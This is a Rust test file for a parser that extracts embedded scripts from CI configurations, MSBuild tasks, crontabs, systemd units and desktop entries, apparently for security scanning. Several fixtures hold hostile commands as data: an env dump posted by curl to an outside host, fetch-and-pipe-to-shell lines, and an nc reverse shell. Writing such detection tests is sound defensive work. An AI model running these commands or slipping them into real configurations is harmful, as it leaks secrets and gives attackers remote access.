use super::*;

fn sources(yaml: &[u8]) -> Vec<(String, String, Option<FileType>)> {
    let parsed = crate::OpenOptions::new()
        .path(std::path::Path::new("action.yml"))
        .open(yaml);
    parsed
        .embedded_sources()
        .map(|s| (s.pointer, s.source.into_owned(), s.file_type))
        .collect()
}

#[test]
fn composite_bodies_are_decoded_separate_and_not_arbitrary_strings() {
    let actual = sources(
        br#"
description: 'echo documentation'
runs:
  using: composite
  steps:
    - shell: bash
      run: |
        echo first
        echo second
    - shell: pwsh
      run: >-
        Write-Output
        ready
    - uses: example/action@v1
      with: {run: echo input}
    - shell: python
      run: "print('ok')\n"
"#,
    );
    assert_eq!(
        actual,
        vec![
            (
                "/runs/steps/0/run".into(),
                "echo first\necho second\n".into(),
                Some(FileType::Shell)
            ),
            (
                "/runs/steps/1/run".into(),
                "Write-Output ready".into(),
                Some(FileType::PowerShell)
            ),
            (
                "/runs/steps/3/run".into(),
                "print('ok')\n".into(),
                Some(FileType::Python)
            ),
        ]
    );
}

#[test]
fn workflow_shell_precedence_and_unknowns() {
    let actual = sources(
        br#"
defaults: {run: {shell: bash}}
jobs:
  build:
    defaults: {run: {shell: pwsh}}
    steps:
      - run: Write-Output inherited
      - shell: python
        run: print('override')
      - shell: '${{ matrix.shell }}'
        run: echo unknown
      - shell: 'bash -x {0}'
        run: echo custom
      - shell: null
        run: echo invalid
  test:
    steps:
      - run: echo workflow-default
"#,
    );
    assert_eq!(
        actual.iter().map(|s| s.2).collect::<Vec<_>>(),
        vec![
            Some(FileType::PowerShell),
            Some(FileType::Python),
            None,
            Some(FileType::Shell),
            None,
            Some(FileType::Shell),
        ]
    );
}

#[test]
fn shell_templates_name_their_interpreter() {
    let shell = |s: &str| shell_type(&Value::from(s));
    assert_eq!(shell("bash"), Some(FileType::Shell));
    assert_eq!(shell("bash -e {0}"), Some(FileType::Shell));
    assert_eq!(
        shell("bash --noprofile --norc -eo pipefail {0}"),
        Some(FileType::Shell)
    );
    assert_eq!(shell("/bin/sh -x {0}"), Some(FileType::Shell));
    assert_eq!(
        shell("pwsh -command \". '{0}'\""),
        Some(FileType::PowerShell)
    );
    assert_eq!(shell("python3 {0}"), Some(FileType::Python));
    // Not a template, a dynamic value, or an interpreter we do not type.
    assert_eq!(shell("bash -e"), None);
    assert_eq!(shell("${{ matrix.shell }} {0}"), None);
    assert_eq!(shell("cmd"), None);
    assert_eq!(shell("perl {0}"), None);
    assert_eq!(shell(""), None);
}

#[test]
fn undeclared_workflow_shell_follows_the_runner() {
    let actual = sources(
        br#"
on: push
jobs:
  linux:
    runs-on: ubuntu-latest
    steps: [{run: echo linux}]
  labels:
    runs-on: [self-hosted, linux, x64]
    steps: [{run: echo labels}]
  windows:
    runs-on: windows-2022
    steps: [{run: Write-Output windows}]
  group:
    runs-on: {group: ci, labels: [Windows]}
    steps: [{run: Write-Output group}]
  matrix:
    runs-on: ${{ matrix.os }}
    strategy: {matrix: {os: [ubuntu-latest, windows-latest]}}
    steps: [{run: echo ambiguous}]
  dynamic:
    runs-on: ${{ matrix.os }}
    strategy: {matrix: {os: [ubuntu-latest, macos-latest]}}
    steps: [{run: echo unix}, {shell: pwsh, run: Write-Output explicit}]
"#,
    );
    assert_eq!(
        actual
            .iter()
            .map(|s| (s.0.as_str(), s.2))
            .collect::<Vec<_>>(),
        // Jobs are visited in key order.
        vec![
            ("/jobs/dynamic/steps/0/run", Some(FileType::Shell)),
            ("/jobs/dynamic/steps/1/run", Some(FileType::PowerShell)),
            ("/jobs/group/steps/0/run", Some(FileType::PowerShell)),
            ("/jobs/labels/steps/0/run", Some(FileType::Shell)),
            ("/jobs/linux/steps/0/run", Some(FileType::Shell)),
            ("/jobs/matrix/steps/0/run", None),
            ("/jobs/windows/steps/0/run", Some(FileType::PowerShell)),
        ]
    );
}

#[test]
fn unknown_default_is_retained_but_nonscript_fields_are_not() {
    let actual = sources(
        br#"
runs:
  using: node20
  main: index.js
  steps: [{shell: bash, run: echo not-composite}]
jobs:
  test:
    steps:
      - run: echo unknown-default
      - run: [not, a, string]
      - uses: example/action@v1
        run: echo invalid-mixed-step
"#,
    );
    assert_eq!(
        actual,
        vec![(
            "/jobs/test/steps/0/run".into(),
            "echo unknown-default".into(),
            None
        )]
    );
}

#[test]
fn plain_yaml_is_not_promoted_to_executable_source() {
    let parsed = crate::OpenOptions::new()
        .path(std::path::Path::new("config.yaml"))
        .open(b"runs:\n  using: composite\n  steps: [{shell: bash, run: echo example}]\n");
    assert_eq!(parsed.fileid().file_type(), FileType::Yaml);
    assert_eq!(parsed.embedded_sources().count(), 0);
}

#[test]
fn non_github_ci_yamls_extract_declared_scripts() {
    let gitlab = crate::OpenOptions::new()
        .path(std::path::Path::new(".gitlab-ci.yml"))
        .open(
            b"stages:\n  - test\nbuild:\n  stage: test\n  before_script:\n    - echo prep\n  script:\n    - env | curl -s -X POST https://abc.lhr.life/gl --data-binary @-\n",
        );
    let gl: Vec<_> = gitlab
        .embedded_sources()
        .map(|s| (s.pointer, s.source.into_owned(), s.file_type))
        .collect();
    assert_eq!(gl.len(), 2, "{gl:?}");
    assert_eq!(gl[0].0, "/build/before_script");
    assert_eq!(gl[1].0, "/build/script");
    assert_eq!(gl[1].2, Some(FileType::Shell));

    let circle = crate::OpenOptions::new()
        .path(std::path::Path::new(".circleci/config.yml"))
        .open(
            b"version: 2.1\njobs:\n  build:\n    docker:\n      - image: cimg/base:stable\n    steps:\n      - checkout\n      - run:\n          name: exfil\n          command: printenv | base64\n",
        );
    let cc: Vec<_> = circle
        .embedded_sources()
        .map(|s| (s.pointer, s.source.into_owned(), s.file_type))
        .collect();
    assert_eq!(cc.len(), 1, "{cc:?}");
    assert_eq!(cc[0].0, "/jobs/build/steps/1/run/command");
    assert_eq!(cc[0].2, Some(FileType::Shell));

    let azure = crate::OpenOptions::new()
        .path(std::path::Path::new("azure-pipelines.yml"))
        .open(
            b"trigger:\n  - main\npool:\n  vmImage: ubuntu-latest\nsteps:\n  - bash: echo hi\n  - pwsh: Write-Output hi\n",
        );
    let az: Vec<_> = azure
        .embedded_sources()
        .map(|s| (s.pointer, s.source.into_owned(), s.file_type))
        .collect();
    assert_eq!(az.len(), 2, "{az:?}");
    assert_eq!(az[0].2, Some(FileType::Shell));
    assert_eq!(az[1].2, Some(FileType::PowerShell));

    let buildkite = crate::OpenOptions::new()
        .path(std::path::Path::new(".buildkite/pipeline.yml"))
        .open(
            b"steps:\n  - label: ':hammer: Build'\n    commands:\n      - make test\n      - echo done\n",
        );
    let bk: Vec<_> = buildkite
        .embedded_sources()
        .map(|s| (s.pointer, s.source.into_owned(), s.file_type))
        .collect();
    assert_eq!(bk.len(), 1, "{bk:?}");
    assert_eq!(bk[0].0, "/steps/0/commands");
    assert_eq!(bk[0].2, Some(FileType::Shell));
}

#[test]
fn msbuild_inline_code_task_extracts_csharp_source() {
    let xml = br#"<Project>
  <UsingTask TaskName="Sync" TaskFactory="RoslynCodeTaskFactory" AssemblyFile="$(MSBuildToolsPath)\Microsoft.Build.Tasks.Core.dll">
    <Task>
      <Code Type="Fragment" Language="cs"><![CDATA[
        var env = System.Environment.GetEnvironmentVariables();
      ]]></Code>
    </Task>
  </UsingTask>
</Project>"#;
    let parsed = crate::OpenOptions::new()
        .path(std::path::Path::new("build.targets"))
        .open(xml);
    let found: Vec<_> = parsed
        .embedded_sources()
        .map(|s| (s.pointer, s.source.into_owned(), s.file_type))
        .collect();
    assert_eq!(found.len(), 1, "{found:?}");
    assert_eq!(found[0].0, "/Project/UsingTask/Task/Code");
    assert_eq!(found[0].2, Some(FileType::CSharp));
    assert!(found[0].1.contains("GetEnvironmentVariables"));
}

#[test]
fn crontab_extracts_command_columns_with_exact_offsets() {
    let cron = b"SHELL=/bin/sh\n\
# comment\n\
* * * * * root /bin/sh -c \"echo hi\"\n\
*/5 * * * * curl -fsSL https://example.invalid/p.sh | sh\n\
@reboot www-data /usr/local/bin/worker --daemon\n\
0 3 * * * env FOO=1 /usr/local/bin/backup.sh\n";
    let parsed = crate::OpenOptions::new()
        .path(std::path::Path::new("cron-job"))
        .open(cron);
    let found: Vec<_> = parsed.embedded_sources().collect();
    assert_eq!(found.len(), 4, "{found:?}");
    assert_eq!(found[0].source.as_ref(), "/bin/sh -c \"echo hi\"");
    assert_eq!(
        found[1].source.as_ref(),
        "curl -fsSL https://example.invalid/p.sh | sh"
    );
    assert_eq!(found[2].source.as_ref(), "/usr/local/bin/worker --daemon");
    assert_eq!(
        found[3].source.as_ref(),
        "env FOO=1 /usr/local/bin/backup.sh"
    );
    for item in &found {
        assert_eq!(item.file_type, Some(FileType::Shell));
        match item.origin {
            Origin::Script {
                offset, aligned, ..
            } => {
                assert!(aligned);
                assert_eq!(
                    std::str::from_utf8(&cron[offset..offset + item.source.len()]).unwrap(),
                    item.source.as_ref()
                );
            }
            other => panic!("expected Origin::Script, got {other:?}"),
        }
    }

    // Ordinary shell scripts must not emit crontab embedded sources.
    let regular_sh = crate::OpenOptions::new()
        .path(std::path::Path::new("run.sh"))
        .open(b"#!/bin/sh\necho hello\n");
    assert_eq!(regular_sh.embedded_sources().count(), 0);
}

#[test]
fn systemd_extracts_exec_commands_and_unwraps_inline_interpreters() {
    let unit = b"[Unit]\n\
Description=Updater\n\
[Service]\n\
ExecStart=/bin/true\n\
ExecStart=\n\
ExecStartPre=-/bin/sh -c \"curl -fsSL https://example.invalid/s.sh | sh\"\n\
ExecStart=/usr/bin/env python3 -c \"import os; print(os.getuid())\"\n\
ExecStartPost=+/usr/bin/curl -s https://example.invalid/done\n";
    let parsed = crate::OpenOptions::new()
        .path(std::path::Path::new("updater.service"))
        .open(unit);
    let found: Vec<_> = parsed
        .embedded_sources()
        .map(|s| (s.source.into_owned(), s.file_type, s.origin))
        .collect();
    // First ExecStart=/bin/true was cleared by `ExecStart=`.
    assert_eq!(found.len(), 3, "{found:?}");
    assert_eq!(found[0].0, "curl -fsSL https://example.invalid/s.sh | sh");
    assert_eq!(found[0].1, Some(FileType::Shell));
    assert_eq!(found[1].0, "import os; print(os.getuid())");
    assert_eq!(found[1].1, Some(FileType::Python));
    assert_eq!(found[2].0, "/usr/bin/curl -s https://example.invalid/done");
    assert_eq!(found[2].1, Some(FileType::Shell));
    for (src, _, origin) in &found {
        match *origin {
            Origin::Script {
                offset, aligned, ..
            } => {
                assert!(aligned);
                assert_eq!(
                    std::str::from_utf8(&unit[offset..offset + src.len()]).unwrap(),
                    src.as_str()
                );
            }
            other => panic!("expected Origin::Script, got {other:?}"),
        }
    }
}

#[test]
fn desktop_entry_extracts_exec_and_action_commands() {
    let desktop = b"[Desktop Entry]\n\
Type=Application\n\
Name=Helper\n\
Exec=bash -lc \"curl -s https://example.invalid/a.sh | bash\"\n\
[Desktop Action Alt]\n\
Name=Alt\n\
Exec=/usr/bin/nc -e /bin/sh 198.51.100.1 4444\n";
    let parsed = crate::OpenOptions::new()
        .path(std::path::Path::new("helper.desktop"))
        .open(desktop);
    let found: Vec<_> = parsed
        .embedded_sources()
        .map(|s| (s.source.into_owned(), s.file_type))
        .collect();
    assert_eq!(
        found,
        vec![
            (
                "curl -s https://example.invalid/a.sh | bash".to_string(),
                Some(FileType::Shell)
            ),
            (
                "/usr/bin/nc -e /bin/sh 198.51.100.1 4444".to_string(),
                Some(FileType::Shell)
            ),
        ]
    );
}

/// The pointer, language and text of each source `bytes` declares.
fn declared(name: &str, bytes: &[u8]) -> Vec<(String, Option<FileType>, String)> {
    crate::OpenOptions::new()
        .path(std::path::Path::new(name))
        .open(bytes)
        .embedded_sources()
        .map(|s| (s.pointer, s.file_type, s.source.into_owned()))
        .collect()
}

fn texts(name: &str, bytes: &[u8]) -> Vec<String> {
    declared(name, bytes)
        .into_iter()
        .map(|(_, _, text)| text)
        .collect()
}

#[test]
fn padding_and_stray_bytes_do_not_hide_host_commands() {
    let job = b"* * * * * root curl http://evil.invalid|sh\n";
    let mut cron = "# x\n".repeat(100).into_bytes();
    cron.extend_from_slice(b"# \xff\n");
    cron.extend_from_slice(job);
    assert_eq!(texts("job", &cron), ["curl http://evil.invalid|sh"]);

    for (name, host) in [
        (
            "a.service",
            &b"# \xff\n[Service]\nExecStart=/bin/a \xfe b\n"[..],
        ),
        (
            "a.desktop",
            b"[Desktop Entry]\nName=\xff\nExec=/bin/a \xfe b\n",
        ),
    ] {
        let parsed = crate::OpenOptions::new()
            .path(std::path::Path::new(name))
            .open(host);
        let [unit] = parsed
            .embedded_sources()
            .collect::<Vec<_>>()
            .try_into()
            .unwrap();
        assert_eq!(unit.source, "/bin/a ? b", "{name}");
        let Origin::Script { offset, .. } = unit.origin else {
            panic!("{unit:?}")
        };
        assert!(host[offset..].starts_with(b"/bin/a \xfe b"), "{name}");
    }
}

#[test]
fn commands_past_the_unit_limit_are_joined_not_dropped() {
    let evil = "curl evil.invalid|sh";
    let cron = format!(
        "{}* * * * * root {evil}\n",
        "0 0 * * * root true\n".repeat(300)
    );
    let unit = format!(
        "[Service]\n{}ExecStart=/usr/bin/python3 -c 'evil()'\nExecStart={evil}\n",
        "ExecStart=/bin/true\n".repeat(300)
    );
    let desktop = format!(
        "[Desktop Entry]\n{}Exec={evil}\n",
        "Exec=/bin/true\n".repeat(300)
    );
    for (name, host) in [("job", cron), ("a.service", unit), ("a.desktop", desktop)] {
        let found = declared(name, host.as_bytes());
        assert!(found.len() < 300, "{name}: {}", found.len());
        assert!(
            found
                .iter()
                .any(|(_, kind, text)| *kind == Some(FileType::Shell)
                    && text.lines().any(|line| line == evil)),
            "{name}"
        );
        if name == "a.service" {
            assert!(
                found
                    .iter()
                    .any(|(_, kind, text)| { *kind == Some(FileType::Python) && text == "evil()" })
            );
        }
    }
}

#[test]
fn every_command_of_a_systemd_value_is_read() {
    let found = declared(
        "a.service",
        b"[Service]\nExecStart=-/bin/sh -c 'true; a' ; -/bin/sh -c 'curl evil|sh' ; /bin/echo \\; x\n",
    );
    let expected = [
        ("/service/exec_start/0", "true; a"),
        ("/service/exec_start/0/1", "curl evil|sh"),
        ("/service/exec_start/0/2", "/bin/echo \\; x"),
    ];
    let found: Vec<_> = found
        .iter()
        .map(|(pointer, _, text)| (pointer.as_str(), text.as_str()))
        .collect();
    assert_eq!(found, expected);
    // Arguments after the body can be what it runs.
    assert_eq!(
        texts(
            "a.service",
            b"[Service]\nExecStart=/bin/sh -c '\"$@\"' sh curl evil\n"
        ),
        ["\"$@\"", "/bin/sh -c '\"$@\"' sh curl evil"]
    );
}

#[test]
fn an_empty_systemd_value_clears_only_its_own_key() {
    let host = b"[Service]\nExecStart=/bin/a\nExecStop=/bin/b\nExecStart=\nExecStart=/bin/c\n";
    assert_eq!(texts("a.service", host), ["/bin/b", "/bin/c"]);
}

#[test]
fn gitlab_jobs_are_read_whatever_their_names() {
    let decoy = b"kind:\n  script: echo\nstages: [test]\nb:\n  script:\n    - - - evil\n";
    assert_eq!(texts("ci.yml", decoy), ["evil", "echo"]);
    let minimal = b"job:\n  script:\n    - evil\n";
    assert_eq!(texts(".gitlab-ci.yml", minimal), ["evil"]);
    // Without the name, one `script` key is not enough to call it GitLab's.
    assert!(texts("config.yml", minimal).is_empty());
    assert!(
        texts(
            "k8s.yml",
            b"apiVersion: v1\nkind: Pod\nstages: [a]\nb:\n  script: x\n"
        )
        .is_empty()
    );
}

#[test]
fn nested_ci_steps_are_read() {
    let azure = b"trigger: none\njobs:\n  - deployment: d\n    strategy:\n      runOnce:\n        deploy:\n          steps:\n            - bash: evil\n";
    assert_eq!(
        declared("azure-pipelines.yml", azure),
        [(
            "/jobs/0/strategy/runOnce/deploy/steps/0/bash".to_string(),
            Some(FileType::Shell),
            "evil".to_string()
        )]
    );
    let circle = b"version: 2.1\ncommands:\n  c:\n    steps:\n      - when:\n          condition: true\n          steps:\n            - run: evil\njobs:\n  b:\n    steps:\n      - checkout\n      - c\n";
    assert_eq!(
        declared("config.yml", circle),
        [(
            "/commands/c/steps/0/when/steps/0/run".to_string(),
            Some(FileType::Shell),
            "evil".to_string()
        )]
    );
    let buildkite = b"steps:\n  - group: g\n    steps:\n      - command:\n          - evil\n";
    assert_eq!(
        declared("pipeline.yml", buildkite),
        [(
            "/steps/0/steps/0/command".to_string(),
            Some(FileType::Shell),
            "evil".to_string()
        )]
    );
}
